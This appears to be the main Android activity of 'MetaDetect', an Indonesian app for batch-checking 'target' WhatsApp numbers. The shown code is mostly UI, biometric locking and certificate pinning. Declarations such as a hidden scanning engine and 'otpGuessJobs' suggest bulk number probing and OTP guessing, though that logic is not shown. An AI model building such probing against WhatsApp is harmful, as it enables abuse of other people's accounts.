package com.wadetector.app

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Intent
import android.content.pm.PackageManager
import android.security.keystore.KeyGenParameterSpec
import android.security.keystore.KeyProperties
import androidx.biometric.BiometricManager
import androidx.biometric.BiometricPrompt
import androidx.core.content.ContextCompat
import java.security.KeyStore
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.SecretKey
import javax.crypto.spec.GCMParameterSpec

import android.animation.AnimatorSet
import android.animation.ObjectAnimator
import android.annotation.SuppressLint
import android.app.AlertDialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.graphics.drawable.RippleDrawable
import android.graphics.drawable.ColorDrawable
import android.os.Bundle
import android.os.Build
import android.os.Environment
import android.net.Uri
import android.content.ContentValues
import android.provider.MediaStore
import android.webkit.ValueCallback
import android.webkit.WebChromeClient
import androidx.activity.result.contract.ActivityResultContracts
import java.io.File
import android.text.InputType
import android.util.TypedValue
import android.util.Base64
import android.util.Log
import android.view.Gravity
import android.view.MotionEvent
import android.view.View
import android.view.animation.DecelerateInterpolator
import android.view.animation.OvershootInterpolator
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Button
import android.widget.EditText
import android.widget.FrameLayout
import android.widget.HorizontalScrollView
import android.widget.ImageButton
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.credentials.ClearCredentialStateRequest
import androidx.credentials.CredentialManager
import androidx.credentials.CustomCredential
import androidx.credentials.GetCredentialRequest
import androidx.credentials.exceptions.GetCredentialCancellationException
import androidx.credentials.exceptions.GetCredentialException
import androidx.credentials.exceptions.NoCredentialException
import com.google.android.libraries.identity.googleid.GetSignInWithGoogleOption
import com.google.android.libraries.identity.googleid.GoogleIdTokenCredential
import com.google.android.libraries.identity.googleid.GoogleIdTokenParsingException
import java.security.SecureRandom
import androidx.core.graphics.ColorUtils
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import kotlinx.coroutines.CancellationException
import okhttp3.ConnectionSpec
import okhttp3.CookieJar
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.CertificatePinner
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import org.json.JSONArray
import java.util.Locale
import java.util.UUID
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.TimeUnit
import kotlin.random.Random

class MainActivity : AppCompatActivity() {

    companion object {
        // Ganti dengan Web Client ID dari Google Cloud Console
        // (APIs & Services → Credentials → OAuth 2.0 Client IDs → Web application)
        private const val WEB_CLIENT_ID = "151686446307-hhmn6h8k3v8gn5o5sib5fabik1o3a7rc.apps.googleusercontent.com"
    }

    private val scope = CoroutineScope(Dispatchers.Main + SupervisorJob())
    private var pendingFileChooser: ValueCallback<Array<Uri>>? = null
    private val filePickerLauncher = registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri ->
        pendingFileChooser?.onReceiveValue(uri?.let { arrayOf(it) })
        pendingFileChooser = null
    }

    private var biometricLockOverlay: FrameLayout? = null
    private var biometricPrompt: BiometricPrompt? = null
    private var biometricPromptShowing = false
    private var biometricUnlockRequired = false
    private var biometricSetupPending = false
    private var pendingLoginAlertPermission = false
    private val historyCryptoLock = Any()
    private val historyStorageDispatcher = Dispatchers.IO.limitedParallelism(1)
    private val securityPrefs by lazy {
        getSharedPreferences("metadetect_security_v1", Context.MODE_PRIVATE)
    }
    private val notificationPermissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestPermission()) { granted ->
            val enabled = pendingLoginAlertPermission && granted
            pendingLoginAlertPermission = false
            securityPrefs.edit().putBoolean("login_alert_enabled", enabled).apply()
            dispatchLoginAlertSettingResult(
                enabled,
                if (enabled) "Notifikasi login di perangkat ini aktif."
                else "Izin notifikasi tidak diberikan; fitur tetap nonaktif."
            )
        }
    private var scanJob: Job? = null
    private var pendingSetupToken: String? = null

    private class AuthApiException(val statusCode: Int, message: String) : Exception(message)

    private lateinit var webView: WebView
    private lateinit var uiWebView: WebView
    private lateinit var inputPhones: EditText
    private lateinit var btnStart: Button
    private lateinit var btnStop: Button
    private lateinit var btnCopyReady: Button
    private lateinit var btnCopyAll: Button
    private lateinit var btnConfig: Button
    private lateinit var statusText: TextView
    private lateinit var resultContainer: LinearLayout
    private lateinit var scrollView: ScrollView
    private lateinit var stickyHeader: LinearLayout
    private lateinit var fabTop: TextView
    private lateinit var statsRow: LinearLayout
    private lateinit var statReady: TextView
    private lateinit var statCooldown: TextView
    private lateinit var statOther: TextView

    private var engineReady = false
    private var senderConnected = false
    private var senderPhone = ""
    private var senderState = "idle" // idle | pairing | connected | error
    private val otpGuessJobs = java.util.concurrent.ConcurrentHashMap<String, kotlinx.coroutines.Job>()
    private val pendingBuilds = ConcurrentHashMap<String, CompletableDeferred<String>>()
    private val pendingParses = ConcurrentHashMap<String, CompletableDeferred<String>>()

    private val readyNumbers = mutableListOf<String>()
    private val fullLogs = mutableListOf<String>()
    private var countReady = 0
    private var countCooldown = 0
    private var countOther = 0

    /** WhatsApp API only — never pin; WA certs rotate independently of our backend. */
    private val waHttpClient: OkHttpClient by lazy {
        OkHttpClient.Builder()
            .cookieJar(CookieJar.NO_COOKIES)
            .connectionSpecs(listOf(ConnectionSpec.MODERN_TLS))
            .connectTimeout(15, TimeUnit.SECONDS)
            .readTimeout(15, TimeUnit.SECONDS)
            .writeTimeout(15, TimeUnit.SECONDS)
            .followRedirects(false)
            .followSslRedirects(false)
            .build()
    }

    /** Auth backend only — certificate pinning for METADETECT_AUTH_API_BASE_URL host. */
    private val authHttpClient: OkHttpClient by lazy {
        val builder = OkHttpClient.Builder()
            .cookieJar(CookieJar.NO_COOKIES)
            .connectionSpecs(listOf(ConnectionSpec.MODERN_TLS))
            .connectTimeout(15, TimeUnit.SECONDS)
            .readTimeout(15, TimeUnit.SECONDS)
            .writeTimeout(15, TimeUnit.SECONDS)
            .followRedirects(false)
            .followSslRedirects(false)

        val authHost = try {
            val base = BuildConfig.AUTH_API_BASE_URL.trim()
            if (base.isNotEmpty()) java.net.URI(base).host else null
        } catch (_: Exception) {
            null
        }
        if (!authHost.isNullOrBlank()) {
            builder.certificatePinner(
                CertificatePinner.Builder()
                    .add(
                        authHost,
                        "sha256/C5+lpZ7tcVwmwQIMcRtPbsQtWLABXhQzejna0wHFr8M=",
                        "sha256/diGVwiVYbubAI3RW4hB9xU8e/CH2GnkuvVFZE8zmgzI=",
                        "sha256/hxqRlPTu1bMS/0DITB1SSu0vd4u/8l8TjPgfaAp63Gc=",
                        "sha256/Vfd95BwDeSQo+NUYxVEEIlvkOlWY2SalKK1lPhzOx78=",
                        "sha256/QXnt2YHvdHR3tJYmQIr0Paosp6t/nggsEGD4QJZ3Q0g=",
                        "sha256/mEflZT5enoR1FuXLgYYGqnVEoZvmf9c2bVBpiOjYQ0c="
                    )
                    .build()
            )
        }
        builder.build()
    }

    // ── palette ──────────────────────────────────────────────
    private val C_BG = "#0A0C10"
    private val C_SURFACE = "#12161C"
    private val C_SURFACE2 = "#161B22"
    private val C_BORDER = "#262D3A"
    private val C_BORDER_SOFT = "#1C222D"
    private val C_TEXT = "#F2F4F7"
    private val C_MUTED = "#98A2B3"
    private val C_DIM = "#667085"
    private val C_ACCENT = "#7C9CFF"
    private val C_READY = "#32D583"
    private val C_COOL = "#FDB022"
    private val C_BAD = "#F97066"
    private val C_WHITE = "#E4E7EC"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        window.statusBarColor = Color.parseColor(C_BG)
        biometricUnlockRequired = securityPrefs.getBoolean("biometric_lock_enabled", false)
        setupUi()
        setupHiddenEngine()
    }

    override fun onResume() {
        super.onResume()
        if (securityPrefs.getBoolean("biometric_lock_enabled", false) &&
            biometricUnlockRequired && !biometricPromptShowing && !biometricSetupPending
        ) {
            showBiometricLockOverlay()
            window.decorView.post { authenticateBiometric(forEnabling = false) }
        }
    }

    override fun onStop() {
        if (securityPrefs.getBoolean("biometric_lock_enabled", false) &&
            !biometricPromptShowing && !biometricSetupPending
        ) {
            biometricUnlockRequired = true
            showBiometricLockOverlay()
        }
        super.onStop()
    }

    override fun onDestroy() {
        scanJob?.cancel()
        scope.cancel()
        if (::webView.isInitialized) webView.destroy()
        pendingFileChooser?.onReceiveValue(null)
        pendingFileChooser = null
        if (::uiWebView.isInitialized) uiWebView.destroy()
        super.onDestroy()
    }

    // ── helpers ──────────────────────────────────────────────
    private fun dp(v: Int): Int =
        TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v.toFloat(), resources.displayMetrics).toInt()

    private fun sp(v: Float): Float =
        TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_SP, v, resources.displayMetrics)

    private fun rounded(fill: String, stroke: String, radius: Int = 12, strokeW: Int = 1): GradientDrawable =
        GradientDrawable().apply {
            setColor(Color.parseColor(fill))
            setStroke(dp(strokeW), Color.parseColor(stroke))
            cornerRadius = dp(radius).toFloat()
        }

    private fun accentBar(colorHex: String): View =
        View(this).apply {
            layoutParams = LinearLayout.LayoutParams(dp(4), LinearLayout.LayoutParams.MATCH_PARENT).apply {
                marginEnd = dp(12)
            }
            background = GradientDrawable().apply {
                setColor(Color.parseColor(colorHex))
                cornerRadius = dp(4).toFloat()
            }
        }

    /** Magnetic-style press: scale down on touch, spring back */
    private fun attachMagnetic(view: View, pressScale: Float = 0.94f) {
        view.setOnTouchListener { v, e ->
            when (e.action) {
                MotionEvent.ACTION_DOWN -> {
                    v.animate().scaleX(pressScale).scaleY(pressScale).setDuration(90).start()
                }
                MotionEvent.ACTION_UP, MotionEvent.ACTION_CANCEL -> {
                    v.animate().scaleX(1f).scaleY(1f)
                        .setDuration(220)
                        .setInterpolator(OvershootInterpolator(2.2f))
                        .start()
                }
            }
            false
        }
    }

    private fun makeBtn(
        label: String,
        fill: String,
        text: String,
        stroke: String,
        weight: Float = 1f
    ): Button {
        return Button(this).apply {
            this.text = label
            isAllCaps = false
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            setTextColor(Color.parseColor(text))
            background = rounded(fill, stroke, 10)
            setPadding(dp(14), dp(10), dp(14), dp(10))
            minHeight = dp(44)
            minimumHeight = dp(44)
            elevation = dp(2).toFloat()
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, weight)
            attachMagnetic(this)
        }
    }

    private fun fadeInReveal(view: View, delayMs: Long = 0) {
        view.alpha = 0f
        view.translationY = dp(18).toFloat()
        view.animate()
            .alpha(1f)
            .translationY(0f)
            .setStartDelay(delayMs)
            .setDuration(320)
            .setInterpolator(DecelerateInterpolator())
            .start()
    }

    // ── UI ───────────────────────────────────────────────────
    private fun setupUi() {
        val root = FrameLayout(this).apply {
            setBackgroundColor(Color.parseColor(C_BG))
        }

        val column = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT
            )
        }

        // Sticky header
        stickyHeader = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor(C_BG))
            setPadding(dp(16), dp(14), dp(16), dp(10))
            elevation = dp(6).toFloat()
        }

        val headerRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }

        val titleBlock = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f)
        }

        val titleView = TextView(this).apply {
            text = "◈ METADETECT"
            typeface = Typeface.create(Typeface.MONOSPACE, Typeface.BOLD)
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 16f)
            setTextColor(Color.parseColor(C_TEXT))
        }
        val subtitle = TextView(this).apply {
            text = "WhatsApp number engine"
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 11f)
            setTextColor(Color.parseColor(C_DIM))
            setPadding(0, dp(2), 0, 0)
        }
        titleBlock.addView(titleView)
        titleBlock.addView(subtitle)

        btnConfig = makeBtn("⚙", C_SURFACE2, C_MUTED, C_BORDER, 0f).apply {
            layoutParams = LinearLayout.LayoutParams(dp(48), dp(44))
            setOnClickListener { showConfigDialog() }
        }

        headerRow.addView(titleBlock)
        headerRow.addView(btnConfig)
        stickyHeader.addView(headerRow)

        // Stats chips (spotlight style)
        statsRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(12), 0, 0)
        }
        statReady = chipView("READY 0", C_READY)
        statCooldown = chipView("COOL 0", C_COOL)
        statOther = chipView("OTHER 0", C_BAD)
        statsRow.addView(statReady)
        statsRow.addView(space(8))
        statsRow.addView(statCooldown)
        statsRow.addView(space(8))
        statsRow.addView(statOther)
        stickyHeader.addView(statsRow)

        column.addView(stickyHeader)

        // Scrollable body
        scrollView = ScrollView(this).apply {
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f
            )
            isSmoothScrollingEnabled = true
            overScrollMode = View.OVER_SCROLL_IF_CONTENT_SCROLLS
            setOnScrollChangeListener { _, _, scrollY, _, _ ->
                fabTop.visibility = if (scrollY > dp(240)) View.VISIBLE else View.GONE
            }
        }

        val body = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(16), dp(8), dp(16), dp(80))
        }

        // Input card (tilt/spotlight surface)
        val inputCard = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = rounded(C_SURFACE, C_BORDER, 14)
            setPadding(dp(14), dp(12), dp(14), dp(12))
            elevation = dp(3).toFloat()
        }

        val inputLabel = TextView(this).apply {
            text = "NOMOR TARGET"
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 10f)
            setTextColor(Color.parseColor(C_DIM))
            setPadding(0, 0, 0, dp(8))
        }
        inputCard.addView(inputLabel)

        inputPhones = EditText(this).apply {
            hint = "081234567890\n+628987654321\n6281122334455"
            setHintTextColor(Color.parseColor("#4A5568"))
            setTextColor(Color.parseColor(C_TEXT))
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 13f)
            gravity = Gravity.TOP or Gravity.START
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_FLAG_MULTI_LINE
            background = rounded("#0E1218", C_BORDER_SOFT, 10)
            setPadding(dp(12), dp(10), dp(12), dp(10))
            minHeight = dp(120)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            )
        }
        inputCard.addView(inputPhones)
        body.addView(inputCard)

        // Action buttons
        val btnRow1 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(12), 0, dp(6))
        }
        btnStart = makeBtn("◈  MULAI CEK", C_WHITE, C_BG, C_WHITE).apply {
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1.4f).apply {
                marginEnd = dp(8)
            }
            setOnClickListener { startBatchCheck() }
        }
        btnStop = makeBtn("⊘  STOP", "#1A1316", C_BAD, "#592522").apply {
            isEnabled = false
            alpha = 0.45f
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f).apply {
                marginStart = dp(0)
            }
            setOnClickListener { stopBatchCheck() }
        }
        btnRow1.addView(btnStart)
        btnRow1.addView(btnStop)
        body.addView(btnRow1)

        val btnRow2 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, 0, 0, dp(10))
        }
        btnCopyReady = makeBtn("✧  READY (0)", C_SURFACE2, C_READY, "#234936").apply {
            layoutParams = LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f).apply {
                marginEnd = dp(8)
            }
            setOnClickListener {
                copyTextToClipboard("Ready Numbers", readyNumbers.joinToString("\n"))
            }
        }
        btnCopyAll = makeBtn("✧  LAPORAN", C_SURFACE2, C_MUTED, C_BORDER).apply {
            setOnClickListener {
                copyTextToClipboard("MetaDetect Report", fullLogs.joinToString("\n"))
            }
        }
        btnRow2.addView(btnCopyReady)
        btnRow2.addView(btnCopyAll)
        body.addView(btnRow2)

        statusText = TextView(this).apply {
            text = "◐  MEMUAT ENGINE..."
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            setTextColor(Color.parseColor(C_MUTED))
            setPadding(dp(4), dp(4), dp(4), dp(12))
        }
        body.addView(statusText)

        val resultsLabel = TextView(this).apply {
            text = "HASIL SCAN"
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 10f)
            setTextColor(Color.parseColor(C_DIM))
            setPadding(0, 0, 0, dp(8))
        }
        body.addView(resultsLabel)

        resultContainer = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
        }
        body.addView(resultContainer)

        scrollView.addView(body)
        column.addView(scrollView)
        // Legacy native screen is retained only as an invisible compatibility layer for scan callbacks.
        // It is never attached as a visible app surface; Liquid Glass is the sole user-facing UI.
        column.visibility = View.GONE
        root.addView(column)

        // Liquid Glass is the only visible UI. Use an opaque matching background so the legacy
        // native screen cannot flash through while the local HTML page is loading.
        uiWebView = WebView(this).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            // Local asset UI only — block broader filesystem / content-provider access from JS.
            settings.allowFileAccess = true
            settings.allowContentAccess = false
            settings.allowFileAccessFromFileURLs = false
            settings.allowUniversalAccessFromFileURLs = false
            if (android.os.Build.VERSION.SDK_INT >= 26) {
                settings.safeBrowsingEnabled = true
            }
            settings.mixedContentMode = android.webkit.WebSettings.MIXED_CONTENT_NEVER_ALLOW
            settings.cacheMode = android.webkit.WebSettings.LOAD_NO_CACHE
            clearCache(true)
            clearHistory()
            addJavascriptInterface(UiBridge(), "AndroidBridge")
            webChromeClient = object : WebChromeClient() {
                override fun onShowFileChooser(
                    webView: WebView?,
                    filePathCallback: ValueCallback<Array<Uri>>?,
                    fileChooserParams: FileChooserParams?
                ): Boolean {
                    pendingFileChooser?.onReceiveValue(null)
                    pendingFileChooser = filePathCallback
                    return try {
                        filePickerLauncher.launch(arrayOf("text/plain", "text/*"))
                        true
                    } catch (e: Exception) {
                        pendingFileChooser?.onReceiveValue(null)
                        pendingFileChooser = null
                        false
                    }
                }
            }
            webViewClient = WebViewClient()
            setBackgroundColor(Color.parseColor("#080a12"))
            setLayerType(View.LAYER_TYPE_HARDWARE, null)
            visibility = View.INVISIBLE
            webViewClient = object : WebViewClient() {
                override fun onPageFinished(view: WebView?, url: String?) {
                    visibility = View.VISIBLE
                    restoreStoredAuthSession()
                }
            }
            loadUrl("file:///android_asset/index.html?v=" + System.currentTimeMillis())
        }
        root.addView(uiWebView, FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.MATCH_PARENT,
            FrameLayout.LayoutParams.MATCH_PARENT
        ))

        // Back-to-top FAB
        fabTop = TextView(this).apply {
            text = "↑"
            gravity = Gravity.CENTER
            typeface = Typeface.MONOSPACE
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 18f)
            setTextColor(Color.parseColor(C_TEXT))
            background = rounded(C_SURFACE2, C_ACCENT, 22, 2)
            elevation = dp(8).toFloat()
            visibility = View.GONE
            layoutParams = FrameLayout.LayoutParams(dp(48), dp(48)).apply {
                gravity = Gravity.BOTTOM or Gravity.END
                setMargins(0, 0, dp(18), dp(18))
            }
            setOnClickListener {
                scrollView.smoothScrollTo(0, 0)
            }
            attachMagnetic(this, 0.9f)
        }
        // Legacy native back-to-top control is intentionally not attached to the Liquid Glass UI.

        installBiometricLockOverlay(root)
        setContentView(root)
    }

    private fun installBiometricLockOverlay(root: FrameLayout) {
        // Liquid Glass terang — putih / biru muda (tanpa kuning)
        val overlay = FrameLayout(this).apply {
            elevation = dp(48).toFloat()
            visibility = View.GONE
            isClickable = true
            isFocusable = true
        }

        val ambient = View(this).apply {
            setBackgroundColor(Color.parseColor("#F2F2F7"))
        }
        overlay.addView(
            ambient,
            FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT
            )
        )

        fun softOrb(color: String, sizeDp: Int, alpha: Float): View =
            View(this).apply {
                background = GradientDrawable().apply {
                    shape = GradientDrawable.OVAL
                    setColor(ColorUtils.setAlphaComponent(Color.parseColor(color), (alpha * 255).toInt()))
                }
            }

        overlay.addView(softOrb("#007AFF", 240, 0.12f), FrameLayout.LayoutParams(dp(240), dp(240)).apply {
            gravity = Gravity.TOP or Gravity.END
            topMargin = dp(-36)
            marginEnd = dp(-52)
        })
        overlay.addView(softOrb("#5AC8FA", 280, 0.10f), FrameLayout.LayoutParams(dp(280), dp(280)).apply {
            gravity = Gravity.BOTTOM or Gravity.START
            bottomMargin = dp(-64)
            marginStart = dp(-72)
        })

        // Kartu putih glass — solid putih lembut, tanpa tint kuning
        val cardShell = FrameLayout(this).apply {
            background = GradientDrawable().apply {
                cornerRadius = dp(34).toFloat()
                setColor(Color.parseColor("#FBFCFE"))
                setStroke(dp(1), Color.parseColor("#FFFFFF"))
            }
            elevation = dp(14).toFloat()
        }

        val panel = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
            setPadding(dp(26), dp(32), dp(26), dp(28))
            setBackgroundColor(Color.TRANSPARENT)
        }

        val logoView = android.widget.ImageView(this).apply {
            layoutParams = LinearLayout.LayoutParams(dp(72), dp(72)).apply {
                gravity = Gravity.CENTER_HORIZONTAL
            }
            scaleType = android.widget.ImageView.ScaleType.FIT_CENTER
            elevation = dp(8).toFloat()
            val resId = resources.getIdentifier("ic_metadetect_logo", "drawable", packageName)
            if (resId != 0) {
                setImageResource(resId)
            } else {
                setImageDrawable(
                    GradientDrawable(
                        GradientDrawable.Orientation.TL_BR,
                        intArrayOf(
                            Color.parseColor("#38D6FF"),
                            Color.parseColor("#1673FF"),
                            Color.parseColor("#7A3CFF")
                        )
                    ).apply { cornerRadius = dp(18).toFloat() }
                )
            }
        }
        panel.addView(logoView)

        val statusPill = TextView(this).apply {
            text = "  Face ID · Touch ID  "
            gravity = Gravity.CENTER
            typeface = Typeface.create(Typeface.SANS_SERIF, Typeface.BOLD)
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 11f)
            setTextColor(Color.parseColor("#0066E6"))
            background = GradientDrawable().apply {
                cornerRadius = dp(99).toFloat()
                setColor(Color.parseColor("#14007AFF"))
                setStroke(dp(1), Color.parseColor("#1F007AFF"))
            }
            setPadding(dp(14), dp(7), dp(14), dp(7))
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply {
                gravity = Gravity.CENTER_HORIZONTAL
                topMargin = dp(18)
            }
        }
        panel.addView(statusPill)

        val title = TextView(this).apply {
            text = "MetaDetect terkunci"
            gravity = Gravity.CENTER
            typeface = Typeface.create(Typeface.SANS_SERIF, Typeface.BOLD)
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 22f)
            setTextColor(Color.parseColor("#1C1C1E"))
            letterSpacing = -0.02f
            setPadding(0, dp(14), 0, dp(8))
        }
        panel.addView(title)

        val description = TextView(this).apply {
            text = "Verifikasi sidik jari, wajah, atau kunci layar perangkat untuk melanjutkan."
            gravity = Gravity.CENTER
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 13.5f)
            setTextColor(Color.parseColor("#3D4152"))
            setLineSpacing(dp(3).toFloat(), 1f)
            setPadding(dp(4), 0, dp(4), dp(16))
        }
        panel.addView(description)

        val capsRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = dp(18) }
        }
        fun miniCap(label: String): TextView = TextView(this).apply {
            text = label
            gravity = Gravity.CENTER
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 11.5f)
            typeface = Typeface.create(Typeface.SANS_SERIF, Typeface.BOLD)
            setTextColor(Color.parseColor("#2F3547"))
            background = GradientDrawable().apply {
                cornerRadius = dp(99).toFloat()
                setColor(Color.parseColor("#FFFFFFFF"))
                setStroke(dp(1), Color.parseColor("#1A1E2850"))
            }
            setPadding(dp(12), dp(8), dp(12), dp(8))
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { marginEnd = dp(6) }
        }
        capsRow.addView(miniCap("Keystore"))
        capsRow.addView(miniCap("Lokal"))
        capsRow.addView(miniCap("Aman"))
        panel.addView(capsRow)

        val unlockButton = TextView(this).apply {
            text = "Buka dengan biometrik"
            gravity = Gravity.CENTER
            typeface = Typeface.create(Typeface.SANS_SERIF, Typeface.BOLD)
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 15f)
            setTextColor(Color.WHITE)
            isClickable = true
            isFocusable = true
            background = GradientDrawable(
                GradientDrawable.Orientation.TOP_BOTTOM,
                intArrayOf(
                    Color.parseColor("#3D9DFF"),
                    Color.parseColor("#007AFF"),
                    Color.parseColor("#0A6CF0")
                )
            ).apply { cornerRadius = dp(99).toFloat() }
            elevation = dp(10).toFloat()
            setPadding(dp(20), dp(15), dp(20), dp(15))
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            )
            attachMagnetic(this, 0.96f)
            setOnClickListener { authenticateBiometric(forEnabling = false) }
        }
        panel.addView(unlockButton)

        val hint = TextView(this).apply {
            text = "Dilindungi Android Keystore"
            gravity = Gravity.CENTER
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 11.5f)
            setTextColor(Color.parseColor("#6B7280"))
            setPadding(0, dp(14), 0, 0)
        }
        panel.addView(hint)

        cardShell.addView(
            panel,
            FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.WRAP_CONTENT
            )
        )

        overlay.addView(
            cardShell,
            FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.WRAP_CONTENT,
                Gravity.CENTER
            ).apply {
                setMargins(dp(26), dp(24), dp(26), dp(24))
            }
        )

        root.addView(
            overlay,
            FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT
            )
        )
        biometricLockOverlay = overlay
        if (securityPrefs.getBoolean("biometric_lock_enabled", false)) {
            overlay.visibility = View.VISIBLE
        }
    }

    private fun showBiometricLockOverlay() {
        val overlay = biometricLockOverlay ?: return
        if (overlay.visibility == View.VISIBLE) return
        overlay.alpha = 0f
        overlay.visibility = View.VISIBLE
        overlay.animate().alpha(1f).setDuration(280).setInterpolator(DecelerateInterpolator()).start()
    }

    private fun hideBiometricLockOverlay() {
        val overlay = biometricLockOverlay ?: return
        if (overlay.visibility != View.VISIBLE) return
        overlay.animate()
            .alpha(0f)
            .setDuration(220)
            .setInterpolator(DecelerateInterpolator())
            .withEndAction {
                overlay.visibility = View.GONE
                overlay.alpha = 1f
            }
            .start()
    }

    private val biometricAuthenticators: Int
        get() = BiometricManager.Authenticators.BIOMETRIC_WEAK or
            BiometricManager.Authenticators.DEVICE_CREDENTIAL

    private fun biometricUnavailableMessage(status: Int): String = when (status) {
        BiometricManager.BIOMETRIC_ERROR_NO_HARDWARE ->
            "Perangkat tidak memiliki sensor biometrik yang didukung."
        BiometricManager.BIOMETRIC_ERROR_HW_UNAVAILABLE ->
            "Sensor biometrik sedang tidak tersedia. Coba lagi."
        BiometricManager.BIOMETRIC_ERROR_NONE_ENROLLED ->
            "Daftarkan sidik jari/wajah atau kunci layar perangkat terlebih dahulu."
        else -> "Biometrik belum siap. Periksa keamanan layar perangkat."
    }

    private fun dispatchBiometricSettingResult(enabled: Boolean, message: String) {
        if (!::uiWebView.isInitialized) return
        uiWebView.evaluateJavascript(
            "window.onBiometricSettingResult && window.onBiometricSettingResult(" +
                enabled + "," + JSONObject.quote(message) + ");",
            null
        )
    }

    private fun setBiometricLock(enabled: Boolean) {
        if (!enabled) {
            securityPrefs.edit().putBoolean("biometric_lock_enabled", false).apply()
            biometricUnlockRequired = false
            biometricSetupPending = false
            hideBiometricLockOverlay()
            dispatchBiometricSettingResult(false, "Kunci biometrik dimatikan.")
            return
        }

        val status = BiometricManager.from(this).canAuthenticate(biometricAuthenticators)
        if (status != BiometricManager.BIOMETRIC_SUCCESS) {
            dispatchBiometricSettingResult(false, biometricUnavailableMessage(status))
            return
        }
        biometricSetupPending = true
        authenticateBiometric(forEnabling = true)
    }

